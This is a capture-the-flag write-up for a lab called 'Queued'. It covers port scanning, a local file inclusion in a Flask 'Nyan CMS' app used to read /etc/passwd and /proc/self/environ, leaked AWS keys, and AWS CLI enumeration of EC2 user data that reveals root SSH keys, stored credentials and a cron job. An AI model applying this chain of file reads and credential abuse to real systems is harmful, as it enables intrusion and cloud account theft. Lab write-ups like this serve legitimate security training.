# Queued

## Objective

A small Software Development company has hired you to test their web and cloud security posture. You must obtain an initial foothold and escalate your privileges within the EC2 instance running the application.

They have planted flags within the EC2 instance. Retrieve both flags to demonstrate impact.

## Recon

### UDP scan

Nothing useful came back from a UDP sweep.

```
┌──(kwk㉿oscp)-[~]
└─$ udpz 44.211.120.71                   
4:17AM INF Starting scan packet_count=189 probe_count=63 service_count=54
4:17AM INF Scan complete duration=18018.710584 end=1796818644393001570 start=1796818626374290968
```

### TCP scan

Rustscan couldn't get a clean read on the host (possibly too large a file/response), and the follow-on Nmap script run via Rustscan reported the host as down:

```
┌──(kwk㉿oscp)-[~]
└─$ rustscan -a 44.211.120.71 --ulimit 5000 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Open ports, closed hearts.

[~] The config file is expected to be at "/home/kwk/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
Open 44.211.120.71:22
Open 44.211.120.71:8080
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -A" on ip 44.211.120.71
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-09 04:19 -0800
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
Initiating Ping Scan at 04:19
Scanning 44.211.120.71 [4 ports]
Completed Ping Scan at 04:19, 3.01s elapsed (1 total hosts)
mass_dns: Using DNS server 172.31.0.2
Initiating Parallel DNS resolution of 0 hosts. at 04:19
Completed Parallel DNS resolution of 0 hosts. at 04:19, 0.00s elapsed
Nmap scan report for 44.211.120.71 [host down, received no-response]
NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 04:19
Completed NSE at 04:19, 0.00s elapsed
Read data files from: /usr/share/nmap
Note: Host seems down. If it is really up, but blocking our ping probes, try -Pn
Nmap done: 1 IP address (0 hosts up) scanned in 3.45 seconds
           Raw packets sent: 8 (304B) | Rcvd: 0 (0B)
```

Rustscan wasn't able to get the details, so a direct Nmap run was used instead:

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.20 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 82:c3:97:7c:27:7c:2b:18:fa:d9:d8:8d:06:85:4b:1e (ECDSA)
|_  256 a4:c8:74:8f:48:41:7b:a2:f8:fe:e1:8b:f4:7a:ec:64 (ED25519)
8080/tcp open  http    Werkzeug httpd 3.0.1 (Python 3.12.3)
|_http-title: Nyan CMS \xE2\x99\xA1 Home
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
|_http-server-header: Werkzeug/3.0.1 Python/3.12.3
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
Uptime guess: 0.000 days (since Wed Dec  9 04:21:11 2026)
Network Distance: 8 hops
TCP Sequence Prediction: Difficulty=259 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Two ports open: **22 (SSH)** and **8080 (HTTP, Werkzeug/Flask — "Nyan CMS")**.

## SSH (port 22)

Public key auth only — no password attack available at this point:

```
┌──(kwk㉿oscp)-[~]
└─$ ssh root@44.211.120.71                                 
The authenticity of host '44.211.120.71 (44.211.120.71)' can't be established.
ED25519 key fingerprint is: SHA256:A2OUXVTWGT+0fbLaG5wOeHE2W89aSZLgUoNrQSI5p5A
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '44.211.120.71' (ED25519) to the list of known hosts.
root@44.211.120.71: Permission denied (publickey).
```

## HTTP (port 8080) — Nyan CMS

### Local File Inclusion

The app's file-fetching feature returns raw file contents without deserializing them, which allows arbitrary local file reads.

![Web Page](images/queue_image1.png)

Confirmed with `/etc/passwd`:

![Vulnerable to LFI PoC](images/queue_image2.png)

Two non-system users were visible:

```
ubuntu:x:1000:1000:Ubuntu:/home/ubuntu:/bin/bash
gregor:x:1001:1001::/home/gregor:/bin/bash
```

### Leaking AWS credentials via `/proc/self/environ`

Using the LFI to read `/proc/self/environ`, the Flask process's environment variables were exposed, including an AWS access key and secret key:

![Got the creds](images/queue_image3.png)

```
LANG=C.UTF-8
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/snap/bin
USER=www-data
LOGNAME=www-data
HOME=/var/www
INVOCATION_ID=8bee351c50904f8eba954bbab3fec5be
JOURNAL_STREAM=10:13230
SYSTEMD_EXEC_PID=2035
MEMORY_PRESSURE_WATCH=/sys/fs/cgroup/system.slice/nyan-cms.service/memory.pressure
MEMORY_PRESSURE_WRITE=c29tZSAyMDAwMDAgMjAwMDAwMAA=
PYTHONUNBUFFERED=1
AWS_ACCESS_KEY_ID=[REDACT]
AWS_SECRET_ACCESS_KEY=[REDACT]
AWS_DEFAULT_REGION=us-east-1
```

## AWS Enumeration

Configure and Verified the leaked keys belong to an IAM user called `web`:

```
┌──(kwk㉿oscp)-[~/hacksmarter/queued]
└─$ aws sts get-caller-identity --profile queued
{
    "UserId": "AIDATV4RBSFGFPGBZIEK7",
    "Account": "253170389324",
    "Arn": "arn:aws:iam::253170389324:user/web"
}
```

This user had permissions to list EC2 instances, which can expose instance user data:

```
┌──(kwk㉿oscp)-[~/hacksmarter/queued]
└─$ aws ec2 describe-instances --profile queued
{
    "Reservations": [
        {
            "ReservationId": "r-05f190dec04007d98",
            "OwnerId": "253170389324",
            "Groups": [],
            "Instances": [
                {
                    "Architecture": "x86_64",
                    "BlockDeviceMappings": [],
                    "ClientToken": "terraform-20261209110041287700000002",
                    "EbsOptimized": false,
                    "EnaSupport": true,
                    "Hypervisor": "xen",
                    "NetworkInterfaces": [],
                    "RootDeviceName": "/dev/sda1",
                    "RootDeviceType": "ebs",
                    "SecurityGroups": [],
                    "StateReason": {
                        "Code": "Client.UserInitiatedShutdown",
                        "Message": "Client.UserInitiatedShutdown: User initiated shutdown"
                    },
                    "VirtualizationType": "hvm",
                    "CpuOptions": {
                        "CoreCount": 1,
                        "ThreadsPerCore": 2
                    },
                    "CapacityReservationSpecification": {
                        "CapacityReservationPreference": "open"
                    },
                    "HibernationOptions": {
                        "Configured": false
                    },
                    "MetadataOptions": {
                        "State": "pending",
                        "HttpTokens": "required",
                        "HttpPutResponseHopLimit": 2,
                        "HttpEndpoint": "enabled",
                        "HttpProtocolIpv6": "disabled",
                        "InstanceMetadataTags": "disabled"
                    },
                    "EnclaveOptions": {
                        "Enabled": false
                    },
                    "BootMode": "uefi-preferred",
                    "PlatformDetails": "Linux/UNIX",
                    "UsageOperation": "RunInstances",
                    "UsageOperationUpdateTime": "2026-12-09T11:00:42+00:00",
                    "MaintenanceOptions": {
                        "AutoRecovery": "default",
                        "RebootMigration": "default"
                    },
                    "CurrentInstanceBootMode": "uefi",
                    "NetworkPerformanceOptions": {
                        "BandwidthWeighting": "default"
                    },
                    ...
```

Spotted the instance ID further down in the output:

```
instance id: i-03e5503e9a7c82b44
```

### Pulling the instance's user data

```
┌──(kwk㉿oscp)-[~/hacksmarter/queued]
└─$ aws ec2 describe-instance-attribute --attribute userData --instance-id i-03e5503e9a7c82b44 --profile queued
{
    "InstanceId": "i-03e5503e9a7c82b44",
    "UserData": {
        "Value": "<base64-encoded bootstrap script>"
    }
}
```

Decoding the base64 `UserData` value revealed the full EC2 bootstrap script, which included:

- A root SSH public key being installed into `/root/.ssh/authorized_keys`
- Creation of the `gregor` user, plus a dedicated **Gregor AWS credential pair** written to `/home/gregor/.aws/credentials`
- Both CTF flags being written to disk
- Setup of the Nyan CMS Flask app as a systemd service (running as `www-data`, bound to `0.0.0.0:8080`) with the same leaked AWS credentials baked in as environment variables
- A cron job running every minute as `gregor`, executing `/opt/report.sh`, which pulls a message from an SQS queue (`reports`) and writes it to `/home/gregor/reports/<filename>`
- SSH password authentication being explicitly re-enabled

Relevant extracted snippets:

```bash
cat > /root/.ssh/authorized_keys <<'ROOTKEY'
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICNs3B4w+a+v7ziPLxZKO0rmWiW6KlhN7+8+dAbkgqIQ root@queued
ROOTKEY

# Gregor's AWS credentials.
cat > /home/gregor/.aws/credentials <<'AWS_CREDENTIALS'
[default]
aws_access_key_id=[REDACT]
aws_secret_access_key=[REDACT]
AWS_CREDENTIALS

# CTF flags.
printf '%s\n' '[REDACT]' > /home/gregor/user.txt
chown gregor:gregor /home/gregor/user.txt
chmod 644 /home/gregor/user.txt

printf '%s\n' '[REDACT]' > /root/root.txt
chown root:root /root/root.txt
chmod 600 /root/root.txt
```
